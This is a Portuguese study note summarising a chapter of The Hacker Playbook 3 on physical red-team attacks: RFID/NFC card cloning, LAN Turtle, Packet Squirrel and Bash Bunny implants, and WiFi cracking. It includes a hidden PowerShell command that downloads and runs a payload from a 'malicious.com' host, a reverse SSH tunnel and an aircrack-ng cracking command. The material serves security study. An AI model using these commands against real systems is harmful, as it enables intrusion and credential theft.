---
tipo: referência
notion_id: 1c3b843c69aa815986ded7f258c5a969
fonte_url: https://app.notion.com/p/1c3b843c69aa815986ded7f258c5a969
titulo_original: 'Capítulo: The Onside Kick'
caminho_original:
- GDS Defence
- Conteúdo
- 'Biblioteca '
- Biblioteca
- The Hacker Playbook 3
- Capítulos
tags_originais:
- Ataques Físicos
ultima_edicao_origem: '2025-03-27T17:46:52.315Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/referencia
- origem/gds-defence
- estudo/capitulo
- tema/avaliacoes-e-escopo
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Biblioteca/Biblioteca/The Hacker Playbook 3/Capítulos/Capítulo The Onside Kick 1c3b843c69aa815986ded7f258c5a969.md
cobertura_conteudo: completa
responsavel: gds_area_14
estado_pendencia: sem_pendencias_identificadas
pendencias: []
papel_estudo: capitulo
obra: The Hacker Playbook 3
capitulo: 6
ordem_leitura: 12
---
# 06 - The Onside Kick

[[14 - Red Team e avaliação de segurança/Livros/The Hacker Playbook 3/00 - Índice - The Hacker Playbook 3|The Hacker Playbook 3]]  ·  [[14 - Red Team e avaliação de segurança/Livros/The Hacker Playbook 3/06 - Exercícios do capítulo 6|Prática]]  ·  [[14 - Red Team e avaliação de segurança/Livros/The Hacker Playbook 3/05 - The Screen|← Anterior]]  ·  [[14 - Red Team e avaliação de segurança/Livros/The Hacker Playbook 3/07 - The Red Zone|Próximo →]]

Tags: Ataques Físicos
Capítulo: 6

# Capítulo 6: O Chute Curto - Ataques Físicos

### **Introdução**

Muitas vezes, em uma campanha de Red Team, comprometer um sistema ou uma rede não é possível apenas através de ataques cibernéticos. Em alguns casos, você precisará recorrer a ataques físicos para ganhar acesso à infraestrutura de TI. Esses ataques podem envolver o uso de hardware especializado, clonagem de cartões de acesso, ou até mesmo invadir fisicamente o local.

Este capítulo abordará algumas das técnicas mais comuns e ferramentas usadas para comprometer fisicamente uma organização, desde a clonagem de cartões RFID até a inserção de dispositivos de rede maliciosos.

Espaço para **imagem de ataque físico, como a inserção de um dispositivo em uma porta USB**.

---

### **Clonadores de Leitores de Cartão**

Uma das formas mais eficazes de obter acesso físico a uma instalação é através da clonagem de cartões de acesso RFID ou NFC, que são comumente usados em sistemas de controle de acesso.

### **Clonagem de Cartões RFID**

Os cartões RFID são amplamente utilizados em prédios corporativos e normalmente operam na frequência de 125kHz. Utilizando um dispositivo como o **Proxmark3**, é possível capturar os dados transmitidos pelo cartão e clonar sua assinatura.

Exemplo de uso do Proxmark3 para clonar um cartão RFID:

```bash
proxmark3> hf search
proxmark3> hf mf mifare
proxmark3> hf mf cload <dump file>
```

Espaço para **imagem de um Proxmark3 em uso para clonar um cartão**.

### **Clonagem de Cartões NFC**

Os cartões NFC, que geralmente operam na frequência de 13.56MHz, também podem ser clonados utilizando dispositivos como o **Chameleon Mini**. Esses dispositivos permitem capturar, armazenar e reproduzir a assinatura de um cartão NFC, proporcionando acesso físico a áreas protegidas.

Espaço para **imagem de clonagem de cartão NFC usando o Chameleon Mini**.

---

### **Ferramentas Físicas para Bypass de Pontos de Acesso**

Mesmo sem um cartão de acesso, é possível obter acesso físico a muitas instalações utilizando ferramentas físicas para burlar sistemas de segurança. Esses ataques geralmente exploram falhas de design ou vulnerabilidades em sistemas de controle de acesso e travas eletrônicas.

### **LAN Turtle**

O **LAN Turtle** é um dispositivo compacto que pode ser conectado à rede interna de uma organização. Ele se disfarça de adaptador de rede ou dispositivo USB e, uma vez conectado, pode fornecer acesso remoto à rede interna. Ele pode ser usado para tunelamento de rede, sniffing de tráfego e até mesmo exfiltração de dados.

Comando básico para configurar um **LAN Turtle** para criar um túnel SSH:

```bash
autossh -f -N -R 8080:localhost:22 user@remote-server
```

Espaço para **imagem do LAN Turtle sendo inserido em uma porta USB**.

### **Packet Squirrel**

Semelhante ao LAN Turtle, o **Packet Squirrel** é um dispositivo de rede discreto que pode ser utilizado para interceptar o tráfego de rede, realizar ataques de MitM (Man-in-the-Middle), e criar backdoors persistentes na rede. Uma vez conectado entre um switch e um computador, ele começa a capturar tráfego ou redirecionar dados para um servidor remoto.

Espaço para **imagem do Packet Squirrel em operação, interceptando tráfego de rede**.

### **Bash Bunny**

O **Bash Bunny** é uma ferramenta poderosa para comprometer rapidamente dispositivos conectados via USB. Ele pode ser programado para executar scripts maliciosos ao ser conectado a uma máquina-alvo, permitindo ataques automatizados como injeção de comandos, execução de scripts PowerShell e extração de credenciais.

Exemplo de script **Bash Bunny** para execução de um comando PowerShell:

```bash
QUACK STRING powershell -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -Command "IEX (New-Object Net.WebClient).DownloadString('http://malicious.com/payload.ps1')"
```

Espaço para **imagem do Bash Bunny sendo inserido em uma porta USB**.

---

### **Invadindo a CyberSpace Kittens**

Vamos ilustrar como um ataque físico pode ser executado usando a rede da **CyberSpace Kittens (CSK)** como exemplo. Digamos que a CSK tenha um prédio protegido por sistemas de controle de acesso RFID e redes segmentadas internamente.

### **Etapas para comprometer fisicamente a rede CSK:**

1. **Reconhecimento**: Observar o uso de cartões RFID ou NFC e identificar os sistemas de controle de acesso.
2. **Clonagem de Cartão**: Usar um Proxmark3 ou Chameleon Mini para capturar e clonar os cartões de acesso dos funcionários.
3. **Acesso Físico**: Usar o cartão clonado para acessar fisicamente o edifício.
4. **Inserção de Dispositivo**: Conectar um LAN Turtle ou Packet Squirrel em uma porta de rede ou usar um Bash Bunny em um computador desprotegido.
5. **Exfiltração de Dados**: Configurar os dispositivos para capturar tráfego ou enviar comandos maliciosos para a rede.

Espaço para **diagrama mostrando o ataque físico na rede CSK**.

---

### **QuickCreds**

A função **QuickCreds** do Bash Bunny permite capturar rapidamente hashes de autenticação e credenciais quando o dispositivo é conectado a uma máquina. Ele utiliza ferramentas como **Responder** e **Impacket** para interceptar hashes NTLM e exfiltrar credenciais armazenadas.

Exemplo de uso do **QuickCreds** com Bash Bunny:

```bash
QUICKCREDS_RUN responder
```

Espaço para **captura de tela de hashes capturados pelo Bash Bunny**.

---

### **BunnyTap**

O **BunnyTap** é um payload para o Bash Bunny que automatiza o processo de sniffing de rede e ataque Man-in-the-Middle, capturando tráfego e injetando pacotes maliciosos. Ele pode ser usado para comprometer rapidamente a comunicação em redes onde o dispositivo foi conectado.

Espaço para **imagem de BunnyTap sendo usado para sniffing em uma rede**.

---

### **WiFi**

Outra forma comum de realizar ataques físicos é através de redes WiFi mal protegidas. Usar ferramentas de sniffing e cracking de WiFi, como **Aircrack-ng** e **Wifite**, permite comprometer redes WiFi que não estão devidamente configuradas.

### **Ataques Comuns em WiFi:**

- **Captura de handshake WPA2**: Capturar o handshake de autenticação WPA2 e tentar crackear offline.
- **Ataque de WPS**: Explorar vulnerabilidades no WPS (Wi-Fi Protected Setup) para obter acesso a redes WiFi.
- **Evil Twin Attack**: Configurar um ponto de acesso malicioso que imita o ponto de acesso legítimo da rede, capturando credenciais quando os usuários tentam se conectar.

Exemplo de uso do **Aircrack-ng** para crackear uma senha WPA2:

```bash
aircrack-ng -w wordlist.txt -b 00:11:22:33:44:55 capture_file.cap
```

Espaço para **imagem do Aircrack-ng capturando tráfego WiFi**.

---

### **Conclusão**

Os ataques físicos são uma parte crítica de qualquer campanha de Red Team. Embora muitos enfoquem na exploração cibernética, a capacidade de comprometer fisicamente uma organização, seja através da clonagem de cartões de acesso ou da inserção de dispositivos maliciosos, é uma habilidade poderosa. Usar dispositivos como o LAN Turtle, Bash Bunny e Proxmark3 oferece um arsenal eficaz para invadir fisicamente uma rede e obter acesso persistente.

Espaço para **imagem final mostrando ferramentas de ataque físico em uso**.
